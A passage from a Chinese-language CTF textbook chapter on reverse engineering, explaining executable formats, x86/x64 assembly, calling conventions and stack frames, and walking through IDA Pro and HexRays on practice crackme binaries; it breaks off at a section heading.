在实践中，由于遗留问题和公司间的竞争，上述每个步骤生成的文件格式有多种。例如，Windows 使用 PE（可移植可执行文件）格式，而 Linux 系统使用 ELF（可执行与可链接格式）格式。由于这两种可执行文件格式都源自 COFF（通用目标文件格式），因此文件结构中的各种概念是相似的。

PE 文件由 DOS 头、PE 文件头、节表和节数据、导入表（如果需要引用外部动态链接库）和导出表（如果可以提供函数供其他程序动态链接，常见于 DLL 文件）组成。

ELF 文件由 ELF 头、节数据、节表、字符串段和符号表组成。

节是程序部分的逻辑划分，通常有特定的名称，例如`.text`或`.code`用于代码节，`.data`用于数据节。在运行时，可执行文件的各个节被加载到内存的不同位置，一个或多个节被映射到一个段中进行管理并节省开销。段是基于该部分内存所需的权限（读、写、执行）划分的。如果在相应的段中执行非法操作，例如在只能读和执行的代码段中执行写操作，就会导致段错误。

PE 和 ELF 的格式细节现已完全公开，并且有大量成熟的工具可用于解析和修改它们。

### 5.1.3 汇编语言基础知识

解析文件后，攻击者面对的是大段的机器码，这些机器码直接由汇编语言生成，因此攻击者在逆向之前需要对汇编语言有基本的了解。

以下是汇编语言关键概念的介绍，以便你快速理解汇编语言。

##### 1. 寄存器、内存与寻址

寄存器是 CPU 的一个组件，是一个高速存储部件，存储容量有限，用于临时存储指令、数据和地址。典型的 IA-32（英特尔架构，32 位）或 x86 架构处理器包含以下在指令中明确可见的寄存器。

*   通用寄存器`EAX`、`EBX`、`ECX`、`EDX`、`ESI`、`EDI`。

*   栈顶指针寄存器`ESP`，栈底指针寄存器`EBP`。

*   指令计数器`EIP`（保存下一条要执行的指令的地址）。

*   段寄存器`CS`、`DS`、`SS`、`ES`、`FS`、`GS`。

对于 x86-64 架构，在这些寄存器的基础上，将`E`前缀改为`R`以标记 64 位，并增加了八个通用寄存器`R8`到`R15`。此外，对于 16 位情况，则去掉`E`前缀。16 位对寄存器的使用有一些限制，由于它不再是主流，本书不再赘述。对于通用寄存器，程序可以使用所有这些寄存器。使用寄存器不同部分时的对应标记如图 5.1 所示，其中`R8`到`R15`的拆分命名约定为`R8d`（低 32 位）、`R8w`（低 16 位）和`R8b`（低 8 位）。

![](img/506531_1_En_5_Fig1_HTML.png)

图 5.1 寄存器的对应标记

CPU 中还有一个标志寄存器，其中每一位代表一个相应标志的值。以下是一些常用标志：

*   `AF`：辅助进位标志，当结果四舍五入到第三位时置为 1。

*   `PF`：奇偶标志，当算术或位运算结果的最低有效字节中 1 的个数为偶数或奇数时置为 1。

*   `SF`：符号标志，当符号为 1（即负数）时置为 1。

*   `ZF`：零标志，当结果全为零时置为 1。

*   `OF`：溢出标志，如果要操作的数是有符号数且发生溢出，则置为 1。

*   `CF`：进位标志，当结果在最高位之上产生进位时置为 1，用于判断无符号数是否溢出。

CPU 不仅可以操作寄存器，还可以操作内存单元。寻址方式有多种。表 5.1 展示了不同的寻址模式、示例及 CPU 的相应操作。

表 5.1 寻址方式

| 寻址模式 | 示例 | 操作 |
| --- | --- | --- |
| 立即寻址 | `1000h` | 数字`1000h` |
| 直接寻址 | `[1000h]` | 内存地址`1000h`处的单元 |
| 寄存器寻址 | `RAX` | `RAX`寄存器。 |
| 寄存器间接寻址 | `[RAX]` | 地址值存储在`RAX`中的内存单元。 |
| 基址寻址 | `[RBP+10h]` | 取`RBP`中的数字作为基址，加上`10h`，访问该地址的内存单元。 |
| 变址寻址 | `[RDI+10h]` | 使用`RDI`作为变址寄存器，将其数字加上`10h`，访问该地址的内存单元。 |
| 基址加变址加偏移 | `[RBX+RSI+10h]` | 逻辑同上。 |

很容易看出`[]`等同于 C 语言中的`*`运算符（间接访问）。

在 x86/x64 架构中，寄存器间接寻址、基址寻址、变址寻址和基址加变址加偏移这四种寻址方式在实现上几乎相同，但存在语义差异。在 16 位时代，这四种寻址方式不能混用。在现代编译器中，编译器会根据语义和优化选择合适的寻址方式，对于 CTF 参与者来说，只需稍作了解即可。



###### x86/x64 汇编语言

x86/x64 汇编语言有两种显示/书写风格：Intel 和 AT&T。本章将使用 Intel 风格。

什么是机器码？什么是汇编语言？机器码是直接在 CPU 上执行的二进制指令，而汇编语言是机器码的人类可读形式。汇编语言与机器码是一一对应的。机器码依赖于 CPU 架构，CTF 中最常用的 CPU 架构是 x86 和 x86-64 (x64)。

x86/x64 汇编指令的基本格式如下：
`操作码 [操作数 1] [操作数 2]`
特别是，操作数的存在和形式由操作码的类型决定。由于篇幅限制，本节无法描述所有指令的格式和功能。表 5.2 给出了几种常见指令的形式、功能和对应的高级语言。入门级的 CTF 参与者不需要熟练编写汇编语言程序；他们只需要了解下面描述的常见指令，并在遇到时能够阅读它们。

**表 5.2 常见指令**

| 指令类型 | 操作码 | 指令示例 | 对应效果 |
| --- | --- | --- | --- |
| 数据传送指令 | `mov` | `mov rax, rbx` | `rax = rbx` |
| | `mov qword ptr [rdi], rax` | `*(rdi) = rax` |
| 寻址指令 | `lea` | `lea rax, [rsi]` | `rax = &*rsi` |
| 算术指令 | `add` | `add rax, rbx` | `rax += rbx` |
| | `add qword ptr [rdi], rax` | `*(rdi) += rax` |
| | `sub` | `sub rax, rbx` | `rax -= rbx` |
| 逻辑运算指令 | `and` | `and rax, rbx` | `rax &= rbx` |
| | `xor` | `xor rax, rbx` | `rax ^= rbx` |
| 函数调用指令 | `call` | `call 0x401000` | 执行地址 `0x401000` 处的函数 |
| 函数返回指令 | `ret` | `ret` | 函数返回 |
| 比较指令 | `cmp` | `cmp rax, rbx` | 根据 `rax` 和 `rbx` 的比较结果更改标志位。 |
| 无条件跳转指令 | `jmp` | `jmp 0x401000` | 跳转到地址 `0x401000` |
| 栈操作指令 | `push` | `push rax` | 将 `rax` 的值压入栈 |
| | `pop` | `pop rax` | 从栈中弹出一个元素到 `rax`。 |

汇编语言中有许多条件跳转指令，它们根据标志位进行条件跳转。条件跳转指令通常前面会有一条 `cmp` 指令用于比较，该指令会相应地设置标志位（对标志位的影响与 `sub` 指令相同）。

表 5.3 列出了常见的条件跳转指令，以及它们与 `cmp` 指令和所依赖的标志位。

**表 5.3 常见条件跳转指令**

| 操作 | 全称 | `cmp a, b` 条件 | 标志位条件 |
| --- | --- | --- | --- |
| `jz`/`je` | jump if zero/equal | `a == b` | `ZF == 1` |
| `jnz`/`jne` | jump if not zero/equal | `a != b` | `ZF == 0` |
| `jb`/`jnae`/`jc` | jump if below/not above or equal/carry | `a < b`，无符号数 | `CF == 1` |
| `ja`/`jnbe` | jump if above/not below or equal | `a > b`，无符号数 | |
| `jna`/`jbe` | jump if not above/below or equal | `a <= b`，无符号数 | |
| `jnc`/`jnb`/`jae` | jump if not carry/not below/above or equal | `a >= b`，无符号数 | `CF == 0` |
| `jg`/`jnle` | jump if greater/not less or equal | `a > b`，有符号数 | |
| `jge`/`jnl` | jump if greater or equal/not less | `a >= b`，有符号数 | |
| `jl`/`jnge` | jump if less/not greater or equal | `a < b`，有符号数 | |
| `jle`/`jng` | jump if less or equal/not greater | `a <= b`，有符号数 | |
| `jo` | jump if overflow | | `OF == 1` |
| `js` | jump if signed | | `SF == 1` |

###### 反汇编

虽然高级语言通常需要复杂的编译过程，但汇编器只是将汇编语句简单地翻译成相应的机器码，并将代码直接放置在一起。因此，我们可以轻松地将机器码反向翻译回汇编语言，这个过程称为反汇编。

如第 5.1.2 节所述，编译过程也会遭受信息损失。虽然我们可以轻松解析和恢复给定指令的内容，但我们必须知道哪些数据是机器码，才能相应地解析它。冯·诺依曼架构模糊了代码和数据之间的区别，代码段中可能存在跳转表、常量池（ARM）、公共常量，甚至是恶意的干扰数据。因此，简单直接地解析指令常常会遇到麻烦。我们需要知道指令的正确起始位置（例如，标签，这是程序中一个在跳转、寻址时可以轻松引用的位置），以指导反汇编工具正确解析代码。

如前所述，在汇编过程中，标签信息会丢失。因为标签用于标识跳转位置，它决定了程序可能执行的位置，这意味着汇编语句的开始。因此，恢复正确的标签信息对于恢复程序执行流至关重要。

尽管信息丢失，我们仍然可以通过几种算法成功恢复程序的执行流。下面描述两种已知的算法：线性扫描反汇编算法和递归下降反汇编算法。

线性扫描反汇编算法简单而粗暴，从代码段的开头逐条解析指令直到结束。其缺点是，一旦数据被插入到代码段中，所有后续的反汇编结果都是错误且无用的。

递归下降反汇编算法是在发现线性扫描反汇编算法的问题后提出的一种新算法。它不是简单地解析指令并显示它们，而是试图预测每条指令执行后程序将如何执行。例如，执行一条普通指令后，将直接执行下一条指令。无条件跳转指令将立即跳转到目标位置，函数调用指令将暂时跳出然后返回继续执行，返回指令将终止当前执行过程，而条件跳转指令可能根据不同的条件跳转到两个不同的位置。该算法首先将一些已知模式与起始位置匹配，然后根据指令的执行模式逐一跟踪程序的执行，最终完全反汇编程序。

###### 调用约定

如果每个开发者使用不同的规则传递函数参数，程序将包含难以想象的错误，并且维护成本将极高。因此，在编译器出现之后，为编译器创建了几种约定，用于指定函数之间传递的参数，称为调用约定。以下是一些常见的调用约定。

###### x86 32 位架构的调用约定

*   `__cdecl`：参数从右到左压入栈，调用者负责清理压入的参数，并在调用完成后将返回值放在 `EAX` 中。此约定用于 x86 平台上的大多数 C 程序。

*   `__stdcall`：参数也从右到左压入栈，被调用方负责在调用完成后清理压入的参数，返回值也放在 `EAX` 中。



### 5.1.3 调用约定与局部变量

*   `_thiscall`：一种专门为类方法优化的调用约定，将类方法的`this`指针放入`ECX`寄存器，然后将其余参数压入栈中。

*   `_fastcall`：一种旨在通过将第一个参数放入`ECX`，第二个放入`EDX`，然后从右向左将后续参数压入栈中来加速调用的约定。

#### (2) x86 64 位架构的调用约定

*   **Microsoft x64 (x86-64) 调用约定**：在 Windows 上使用，前四个参数分别放入`RCX`、`RDX`、`R8`和`R9`寄存器，然后从右向左将剩余参数压入栈中。

*   **SystemV x64 调用约定**：在 Linux 和 MacOS 上使用，比 Microsoft 的版本多两个寄存器，使用`RDI`、`RSI`、`RDX`、`RCX`、`R8`、`R9`寄存器传递前六个参数，其余参数从右向左压入栈中。

#### 5.1.3.1 局部变量

编写程序时，程序员经常使用局部变量。但在汇编语言中只有寄存器、栈、可写段和堆，函数的局部变量应该存储在哪里？需要注意的是，局部变量是“易失的”：一旦函数返回，所有局部变量都将失效。考虑到这一特性，局部变量存储在栈上，每次调用函数时，程序会在栈上分配一个空间来存储局部变量。每个函数执行时都有一个局部变量区域、一个存储返回地址的区域和一个参数区域，如图 5.2 所示。

![图 5.2](img/506531_1_En_5_Fig2_HTML.png)

**图 5.2** 局部变量区域

每个函数自身的栈区域被称为帧，也称为栈帧。然而，栈的内存区域不是固定的，栈帧的位置会随着调用路径而变化，那么如何正确引用局部变量呢？

尽管栈的内容随着压栈和出栈而变化，但函数中局部变量相对于函数栈帧的偏移量是固定的。因此，是时候引入`ebp`了，它是一个用于存储当前栈帧位置的寄存器，具体来说是一个帧指针。程序在函数初始化期间将`ebp`分配到栈帧中的一个位置，这样所有局部变量都可以通过`ebp`来引用。由于`ebp`也被父函数使用，因此有必要在函数开始时保存`ebp`，然后将`ebp`分配给自己的栈帧，这是汇编代码中的经典组合：

```asm
push ebp
mov ebp, esp
```

函数的栈帧由四部分组成：局部变量、父栈帧的值、返回地址和参数。可以看出，初始化后`ebp`指向父栈帧地址的存储位置。因此，`*ebp`形成了一个表示函数调用链的链接表。

随着编译技术的发展，编译器也可以通过跟踪指令执行时栈的位置来使用`esp`引用局部变量，而不是使用`ebp`。这节省了保存`ebp`的时间，并增加了可用通用寄存器的数量，从而可以提高程序性能。

函数有两种类型：带有帧指针的函数和经过优化没有帧指针的函数。现代分析工具如`IDA Pro`将使用高级栈指针跟踪方法来分析这两种类型的函数，因此可以正确处理局部变量。

### 5.1.4 常用工具简介

本节介绍软件逆向工程中常用的工具。

#### 1. IDA Pro

`IDA`（Interactive DisAssembler Pro）是一个强大的静态分析和动态调试可执行文件的工具。它支持但不限于`x86/x64`、`ARM`、`MIPS`、`PE`、`ELF`等。`IDA`集成了`Hex-Rays`，这是一个强大的反编译器，可以将汇编语言反编译为伪代码的 C 语言，可以大大减少分析程序的工作量，其界面如图 5.3 和 5.4 所示。

![图 5.3](img/506531_1_En_5_Fig3_HTML.png)

**图 5.3** IDA 反汇编界面

![图 5.4](img/506531_1_En_5_Fig4_HTML.png)

**图 5.4** IDA 反编译器界面

#### 2. OllyDbg 和 x64dbg

`OllyDbg`是 Windows 32 位环境下优秀的调试器，其最强大的功能是可扩展性。然而，`OllyDbg`不再支持 64 位环境，许多人转向了`x64dbg`。

`OllyDbg`和`x64dbg`的界面如图 5.5 和 5.6 所示。

![图 5.5](img/506531_1_En_5_Fig5_HTML.png)

**图 5.5** OllyDbg 界面

![图 5.6](img/506531_1_En_5_Fig6_HTML.png)

**图 5.6** X64dbg 界面

#### 3. GNU Binary Utilities

`GNU Binary Utilities`（`binutils`）是 GNU 提供的一组二进制文件分析工具。包含的工具如表 5.4 所示。图 5.7 和 5.8 展示了`binutils`中工具的简单应用示例。

**表 5.4** GNU 二进制工具

| 命令 | 功能 | 命令 | 功能 |
| :--- | :--- | :--- | :--- |
| `as` | 汇编器 | `nm` | 显示目标文件中的符号 |
| `ld` | 链接器 | `objcopy` | 复制目标文件并在过程中修改它 |
| `gprof` | 性能分析工具 | `objdump` | 显示目标文件的信息并可进行反汇编 |
| `addr2line` | 从目标文件的虚拟地址获取文件的行号或符号 | `ranlib` | 为静态库生成索引 |
| `ar` | 创建、修改和检索静态库 | `readelf` | 显示 ELF 文件的内容 |
| `c++filt` | 解码 C++中的符号 | `size` | 列出文件和节的大小 |
| `dlltool` | 创建 Windows 动态库 | `strings` | 列出二进制可显示字符串 |
| `gold` | 另一个链接器 | `strip` | 从目标文件中移除符号 |
| `nlmconv` | 转换为 NetWare 可加载模块目标文件格式 | `windmc` | 生成 Windows 消息资源 |
| `windres` | Windows 资源编译器 | | |

![图 5.7](img/506531_1_En_5_Fig7_HTML.png)

**图 5.7** `readelf`示例

![图 5.8](img/506531_1_En_5_Fig8_HTML.png)

**图 5.8** `objdump`示例

#### 4. GDB

`GDB`（GNU Debugger）是一个 GNU 命令行调试器，具有强大的调试功能，并支持对具有调试符号的程序进行源代码级调试。它还支持用 Python 编写的扩展，如`gdb-peda`、`pef`和`pwndbg`。图 5.9 显示了启动`GDB`时的提示信息，图 5.10 显示了使用`gef`插件时的命令行界面。

![图 5.9](img/506531_1_En_5_Fig9_HTML.png)

**图 5.9** 启动`GDB`时的提示信息

![图 5.10](img/506531_1_En_5_Fig10_HTML.png)

**图 5.10** GEF 插件

## 5.2 静态分析

逆向工程最基本的方法是静态分析。它不运行二进制文件，而是直接分析二进制文件中的各种信息，如机器指令。目前，静态分析最常用的工具是`IDA Pro`。本节介绍基于`IDA Pro`的静态分析通用方法。

### 5.2.1 IDA 使用简介

本节所需的文件是`1-helloworld`。

#### 1. 打开文件



##### IDA Pro 使用简介

IDA Pro 是业界最成熟、最先进的反汇编工具之一，采用递归下降反汇编算法。本节将简要介绍 IDA Pro 的使用方法。

安装后，许可证窗口会弹出，您可以按照图形界面的指示进入快速启动界面，参见图 5.11。

![图 5.11 快速启动界面](img/506531_1_En_5_Fig11_HTML.png)

在界面中点击 `New` 按钮，然后在对话框中选择要打开的文件。您也可以点击 `Go` 按钮并将文件拖入打开的界面。此外，点击“Previous”按钮，双击列表项可以快速打开之前打开过的文件。

请注意，在打开文件之前需要选择正确的架构版本（32 位/64 位）。您可以通过 `file` 等工具查看文件架构信息，但更便捷的解决方案是使用任意架构打开 IDA，然后在加载文件时您就会知道文件架构信息，参见图 5.12。IDA 在“Load a new file”对话框中显示此文件是具有 x86-64 架构的 ELF64 文件。

![图 5.12 “Load a new file”对话框](img/506531_1_En_5_Fig12_HTML.png)

###### 加载文件

“Load a new file”对话框中的选项主要面向高级用户，初学者可以使用默认设置而不进行更改，点击“OK”按钮加载文件并进入 IDA。此时可能会弹出一个对话框，询问是否使用“Proximity Browser”，点击“No”按钮进入正常的反汇编界面。IDA 将为该文件生成一个数据库（IDB），并将整个文件所需的内容存储在其中，参见图 5.13。因此，后续分析不再需要访问输入文件，对数据库的所有修改都独立于输入文件。

![图 5.13 IDA 界面](img/506531_1_En_5_Fig13_HTML.png)

图 5.13 中的界面分为几个部分，下面将进行描述。

*   **导航栏**：显示程序中不同数据类型的分布（常见函数、数据、未定义等）。
*   **主反汇编窗口**：显示反汇编结果、控制流图等，可以拖动和选择。
*   **函数窗口**：显示所有函数名称和地址（可以通过拖动下方的滚动条查看），可以通过 `Ctrl+F` 进行过滤。
*   **输出窗口**：显示 IDA 运行期间的日志，您可以在输入框中输入命令并执行它们。
*   **状态指示器**：如果显示“AU: idle”，表示 IDA 已完成程序的自动分析。

在反汇编窗口中，使用右键菜单或空格键可以在控制流图和文本界面反汇编之间切换，参见图 5.14。

![图 5.14 IDA 文本界面](img/506531_1_En_5_Fig14_HTML.png)

###### 数据类型操作

IDA 的一个亮点是用户可以通过界面交互自由控制反汇编过程。IDA 在此过程中已尽力为用户自动定义大量位置。例如，IDA 已将代码段中的大部分数据正确标记为代码类型并进行反汇编，并将特殊段中的一些位置标记为 8 字节整数 `qword`。但 IDA 的能力有限，并非所有数据类型都能在一般情况下正确标记。可以通过正确定义 1 字节或一段区域的类型来纠正，这将带来更好的反汇编体验。

IDA 在 7.3 版本之前没有撤销功能，因此在操作前需要小心，并知道如何恢复这些操作。

用户可以通过地址的颜色来区分位置的数据类型。对于标记为代码的位置，地址将显示为黑色；对于标记为数据的位置，地址将显示为灰色；对于未定义数据类型的位置，地址将显示为黄色。参见图 5.15。

![图 5.15 通过地址颜色区分位置的数据类型](img/506531_1_En_5_Fig15_HTML.png)

以下部分描述了一些可以定义数据类型的快捷键。您需要将焦点（光标）放在相应的行上才能使用这些快捷键。

*   `U`（Undefine）键：取消某处现有的数据类型定义，将弹出确认对话框，点击“Yes”按钮。
*   `D`（Data）键：将位置标记为数据类型。当您按下 `D` 时，该位置的数据类型将在 1 字节（`byte/db`）、2 字节（`word/dw`）、4 字节（`dword/dd`）和 8 字节（`qword/dq`）之间循环。如果该位置及其附近完全未定义，则不会弹出确认对话框。
*   `C`（Code）键：将位置标记为代码类型。确认对话框的时机与 `D` 键类似。将其定义为指令后，IDA 将从此位置自动执行递归下降反汇编。

以上是定义数据的基本快捷键。为了应对日益复杂的数据类型，IDA 还内置了数组、字符串等数据类型。

*   `A`（ASCII）键：从该位置开始定义以 `\0` 结尾的字符串类型，参见图 5.16。
*   `*` 键：将位置定义为数组，将弹出对话框设置数组的属性。
*   `O`（Offset）键：将其定义为地址偏移，参见图 5.17。

###### 函数操作

实际上，反汇编并非完全连续，而是由分散在各处的函数拼凑而成。每个函数都有局部变量、调用约定等信息，控制流图只能在函数内生成和显示。因此，正确定义函数也很重要。

*   **删除函数**：在函数窗口中选择该函数，然后按 `Delete` 键。
*   **定义函数**：在反汇编窗口中选择相应的行，然后按 `P`。
*   **修改函数参数**：在函数窗口中选择并按 `Ctrl+E`，或在反汇编窗口中的函数内按 `Alt+P`。

定义函数后，IDA 可以执行许多函数级分析，例如调用约定分析、栈变量分析、函数调用参数分析等。这些分析对于恢复反汇编的高级语义非常有帮助。

###### 导航操作

可以通过鼠标点击在函数之间切换，但随着程序规模的增大，使用这种方法定位变得不切实际；IDA 具有导航历史记录功能，类似于资源管理器和浏览器历史记录，允许您前进和后退到特定视图。

*   返回上一位置：`Esc`。
*   前进到下一位置：`Ctrl+Enter`。
*   跳转到特定位置：`G`，然后您可以输入地址/已定义的名称。
*   跳转到某个段：`Ctrl+S`，然后选择一个段。

###### 类型操作



IDA 开发了一套类型分析系统，用于处理 C/C++的各种数据类型（函数声明、变量声明、结构体声明等），并允许用户自由指定它们。这无疑使反汇编更加准确。在选择变量或函数后按`Y`键，会弹出“请输入类型声明”对话框，输入正确的 C 类型，IDA 将自动解析并应用该类型。

###### 7. IDA 的操作模式

IDA 的快捷键设计遵循一定的规律，因此我们可以记住这些快捷键，使逆向工程更快、更顺手。

![图 5.16](img/506531_1_En_5_Fig16_HTML.png)
*图 5.16：定义了一个字符串*

![图 5.17](img/506531_1_En_5_Fig17_HTML.png)
*图 5.17：定义了一个地址偏移*

以下是在日常实践中总结的一些操作模式和学习技巧。

*   IDA 反汇编窗口中的各种操作在选中和未选中状态下具有不同的功能。例如，当反汇编窗口被选中时，与`C`键对应的操作可以为递归下降反汇编指定扫描区域。

*   IDA 反汇编窗口中的一些快捷键在多次使用时可能具有不同的功能，例如，`O`键在相同位置第二次使用时会恢复第一次操作。

*   IDA 的右键快捷菜单上标有各种快捷键。

*   IDA 的对话框有可以通过按首字母而不是鼠标点击的按钮（例如，“是”按钮可以通过按`Y`键而不是鼠标点击）。

通过掌握这些模式，我们可以快速学习 IDA 的快捷键，而且大多数快捷键功能不需要控制键（`Ctrl`、`Alt`、`Shift`），这使得 IDA 的操作更加方便。

###### 8. IDAPython

`IDAPython`是 IDA 内置的 Python 环境，允许你通过接口执行各种数据库操作。它可以执行 IDA SDK 中的大多数 C++函数和所有 IDC 函数，可以说兼具 IDC 的便利性和 C++ SDK 的强大功能。按`Alt+F7`，或选择“文件 → 脚本文件”菜单，可以执行 Python 脚本文件；输出窗口中还有一个 Python 控制台框，可以临时执行 Python 语句；按`Shift+F2`或选择“文件 → 脚本命令”菜单命令打开脚本面板，并将“脚本语言”更改为“Python”，即可获得一个简单的编辑器，参见图 5.18。

![图 5.18](img/506531_1_En_5_Fig18_HTML.png)
*图 5.18：编辑器*

###### 9. IDA 的其他功能

在 IDA 菜单栏的“视图 → 打开子视图”下可以打开各种类型的窗口，参见图 5.19。

*   字符串窗口：按`Shift+F12`打开，参见图 5.20，它可以识别二进制文件中的字符串，双击可在反汇编窗口中定位目标字符串。

*   十六进制窗口：默认打开，你可以按`F2`修改数据库中的数据，然后再次按`F2`应用修改。

![图 5.19](img/506531_1_En_5_Fig19_HTML.png)
*图 5.19：打开子视图*

![图 5.20](img/506531_1_En_5_Fig20_HTML.png)
*图 5.20：字符串窗口*

### 5.2.2 HexRays 反编译器入门

第 5.2.1 节描述的 IDA 基本操作，使 IDA 能够正确识别位置中的数据类型和函数。这些操作部分恢复了可执行文件中提到的链接器和汇编器造成的信息损失（参见第 2.4.7 节）。本节介绍的反编译器将尝试恢复编译器造成的信息损失，并继续将函数恢复为可读的形式。因此，要使反编译器正常工作，需要正确定义数据类型并正确识别函数。

本节介绍了当今世界上最先进、最复杂的反编译器——`HexRays 反编译器`，它作为 IDA 的插件运行，由与 IDA 相同的公司开发。`HexRays`充分利用 IDA 确定的函数局部变量和数据类型，经过优化后生成类似 C 的伪代码。用户可以浏览生成的伪代码、添加注释、重命名标识符、修改变量类型、切换数据显示格式等。

#### 1. 生成伪代码

本节的挑战是`2-simpleCrackme`。要使用此插件，你需要让它生成伪代码。生成伪代码的操作非常简单，只需在反汇编窗口中定位目标函数并按`F5`。当插件运行完成后，它将打开一个显示反编译伪代码的窗口，参见图 5.21。

![图 5.21](img/506531_1_En_5_Fig21_HTML.png)
*图 5.21：2-simpleCrackme.c 伪代码*

当光标移动到标识符、关键字或常量上时，其他位置的相同内容也会被高亮显示，便于查看和操作。

#### 2. 伪代码组成

`HexRays`生成的伪代码结构如下：第一行是函数的原型，然后是局部变量的声明区域，最后是函数的语句。

该区域的上部是变量声明。有时对于较大的函数，该区域太长难以阅读，你可以通过点击“折叠声明”来折叠它。

请注意，每个局部变量后面的注释表示变量的位置。此信息将有助于理解相应汇编代码的行为。

此外，伪代码中的大多数变量名是自动生成的，可能因机器或 IDA 版本的不同而异。

#### 3. 修改标识符

查看 IDA 生成的伪代码`2-simpleCrackme.c`（参见图 5.22），你可以看到`HexRays`功能强大，自动命名了许多变量。然而，这些变量名没有意义。随着函数变大，没有意义的变量名会严重影响分析效率。因此，`HexRays`为用户提供了更改标识符名称的功能：将光标移到标识符上，按`N`键调出“更改名称”对话框。然后在输入框中输入有效的名称，点击确定按钮。修改后的伪代码更易于阅读和分析。

![图 5.22](img/506531_1_En_5_Fig22_HTML.png)
*图 5.22：2-simpleCrackme.c 伪代码*

注意：IDA 通常允许使用符合 C 语法的标识符，但使用某些前缀作为保留。如果提示错误，应根据提示更改名称。

#### 4. 切换数据显示格式




重命名后，`2-simpleCrackme.c` 的伪代码已恢复到与源代码相似的状态（参见图 5.22）。然而，许多常量未以正确的格式显示，例如源代码中的 `0x66` 变成了十进制数 `102`。`a` 和 `A` 被转换为其对应的 ASCII 码 `97` 和 `65`。HexRays 的功能不足以自动标记这些常量，但 HexRays 确实提供了以各种格式显示常量的功能。将光标移动到常量上，然后右键单击并从弹出的快捷菜单中选择相应的格式，参见图 5.23。

![](img/506531_1_En_5_Fig23_HTML.png)

图 5.23

弹出的快捷菜单

*   十六进制：十六进制显示，快捷键是 `H`，可以从其他格式转换回数字。
*   八进制：八进制显示。
*   字符：将常量转换为类似 `A` 的格式，快捷键是 `R`。
*   枚举：将常量转换为枚举中的值，快捷键是 `M`。
*   取反：根据补码将常量解析为负数，快捷键是 `_`。
*   按位取反：按位反转常量，类似于 C 语言中的 `~0xF0`。快捷键是 `~`。

手动转换显示格式后，反编译的伪代码与源代码更加一致，如图 5.24 所示。

![](img/506531_1_En_5_Fig24_HTML.png)

图 5.24

伪代码

有时 HexRays 快捷键可能无法触发，失败时请尝试使用右键快捷菜单。

#### 5. 修改变量类型

本节的挑战是 `2-simpleCrackme_O3`。在编译器优化后，恢复语义的难度呈指数级增长。即使 HexRays 功能极其强大，在面对复杂的编译器优化时也常常出现问题。本节使用 GCC 以 O3 优化生成的可执行文件。相同的源代码可能经历复杂的编译器优化过程，生成的伪代码变化相当大，参见图 5.25。

![](img/506531_1_En_5_Fig25_HTML.png)

图 5.25

`2-simpleCrackme_O3` 伪代码

事实上，原始的字符串赋值操作已变为 128 位浮点赋值、64 位 `qword` 赋值和 32 位 `dword` 赋值，因此 HexRays 将字符串数组识别为三个变量：`__m128i` 类型的 `v6`、`__int64` 类型的 `v7` 和 `int` 类型的 `v8`，导致生成的伪代码可读性较差。

*   提示：`byte` - 1 字节整数，8 位，`char`，`__int8`。
    `word` - 2 字节整数，16 位，`short`，`__int16`。
    `dword` - 4 字节整数，32 位，`int`，`__int32`。
    `qword` - 8 字节整数，64 位，`__int64`，`long long`。

变量 `v6`、`v7` 和 `v8` 实际上是整个字符串数组。如果用户能指定正确的变量类型，反编译的准确性和可读性将大大提高。

HexRays 充分利用了上述 IDA 的类型分析系统。在要修改的标识符上按 `Y`，会弹出一个对话框，可以修改类型。对于这个程序，计算得出这三个变量实际上是一个以 `v6` 开头的 28（16+8+4）字节的 `char` 数组，因此对应的 C 类型是 `char[28]`（可以在类型声明中省略标识符）。

因此，将光标移动到 `v6` 上，然后按 `Y`。输入 `char[28]`，将弹出一个确认对话框，询问是否覆盖后续变量。

再次重命名这些变量使伪代码更具可读性，如图 5.26 所示。

![](img/506531_1_En_5_Fig26_HTML.png)

图 5.26

`2-simpleCrackme_O3`

HexRays 不仅支持修改局部变量的类型，还支持参数类型、函数原型、全局变量类型等。事实上，HexRays 不仅支持这些简单类型，还支持构造体、枚举、结构体等 C 语言类型。按 `Shift+F1` 可调出“本地类型”窗口，从中可以操作 C 语言中的各种类型。按 `Insert` 或右键单击可调出“添加类型”对话框，参见图 5.27。IDA 会解析并存储它们。此外，你可以通过按 `Ctrl+F9` 或选择“文件 → 加载文件 → 解析 C 头文件”菜单命令来加载 C 头文件。

![](img/506531_1_En_5_Fig27_HTML.png)

图 5.27

本地类型窗口

添加自定义类型后，你可以在设置变量类型时使用它们。HexRays 会根据类型自动执行解析操作，例如显示结构体访问、显示枚举等。

在逆向过程中，各种类型可能会被错误识别，我们需要利用 C 语言编程经验来正确设置构造体、普通指针、结构体指针和整数等变量。

你可以在 HexRays 中强制增加变量类型的长度（如上所述，将 `__m128` 更改为 `char[28]`），但将长变量类型更改为短类型通常会触发“抱歉，无法更改变量类型”的警告（例如，将上面的变量 `char[28]` 更改回 `char[27]` 会导致错误）。因此，在延长变量类型时需要小心。如果不慎修改错误，可以删除函数并重新定义函数以重置其各种信息。

#### 6. 完成分析

将伪代码微调到适合你阅读的水平后，就可以开始分析了。显然，这个程序实现了一个仿射密码，其逆向方法足够简单。你可以自己完成解密。

### 5.2.3 IDA 和 HexRays 的高级用法

以上描述了 IDA 和 HexRays 的基本操作，下面描述如何处理一些常见问题。

#### 1. 如何找到 `main()` 函数

许多可执行文件在 Windows 或 Linux 中并不以 `main()` 函数开头。它们可能由 CRT（C 运行时）初始化，然后跳转到 `main()` 函数。查找 `main()` 函数的技巧如下。

*   `main()` 函数通常位于可执行文件的前部（因为许多链接器首先处理目标文件）。
*   VC 的入口点（IDA 的 `start()` 函数）会直接调用 `main()` 函数，并且 `start()` 函数中调用的函数有三个参数，返回值会传递给 `exit()` 函数。
*   GCC 将 `main()` 函数的地址传递给 `__libc_start_main` 来调用 `main()` 函数，你可以通过查看调用的参数来找到 `main()` 函数的地址。

#### 2. 手动应用 FLIRT 签名

在 IDA 中，有一类函数与众不同：在函数列表中背景色为青色的函数。这些函数是由 IDA 的 FLIRT 函数签名识别库识别的。按 `Shift+F5` 打开签名列表，显示已应用的函数签名库，参见图 5.28。事实上，这个文件是由 VS2019 Preview 生成的，而 IDA 7.0 发布于 2017 年，因此它对最新版本的 VS 支持较差（图 5.29）。

![](img/506531_1_En_5_Fig28_HTML.png)

图 5.28

已应用的库模块列表

![](img/506531_1_En_5_Fig29_HTML.png)

图 5.29

导航栏

事实上，IDA 可以识别大多数函数。在函数签名库列表中按 `Insert`，可以添加新的签名进行匹配，参见图 5.30。

![](img/506531_1_En_5_Fig30_HTML.png)

图 5.30

函数签名库列表




通过应用所述的相应函数签名库，可以识别出大量函数，参见图 5.31。

##### 3. 处理 HexRays 失败案例

